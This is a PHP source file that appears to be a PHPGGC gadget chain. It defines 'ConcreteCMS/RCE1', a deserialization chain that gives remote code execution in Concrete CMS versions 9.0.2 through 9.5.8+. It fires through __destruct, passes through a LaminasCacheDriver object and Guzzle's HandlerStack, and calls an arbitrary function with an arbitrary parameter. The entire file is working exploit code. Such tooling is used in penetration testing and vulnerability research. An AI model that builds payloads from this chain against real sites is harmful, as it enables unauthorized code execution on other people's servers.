<?php

namespace GadgetChain\ConcreteCMS;

class RCE1 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '9.0.2 <= 9.5.8+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Needs guzzlehttp/guzzle 6.x or 7.x, which Concrete CMS 9 installs.
    The last step, HandlerStack::resolve(), comes from Guzzle/RCE2 by mir-hossein.';

    public function generate(array $parameters)
    {
        return new \Concrete\Core\Cache\Adapter\LaminasCacheDriver(
            $parameters['function'],
            $parameters['parameter']
        );
    }
}
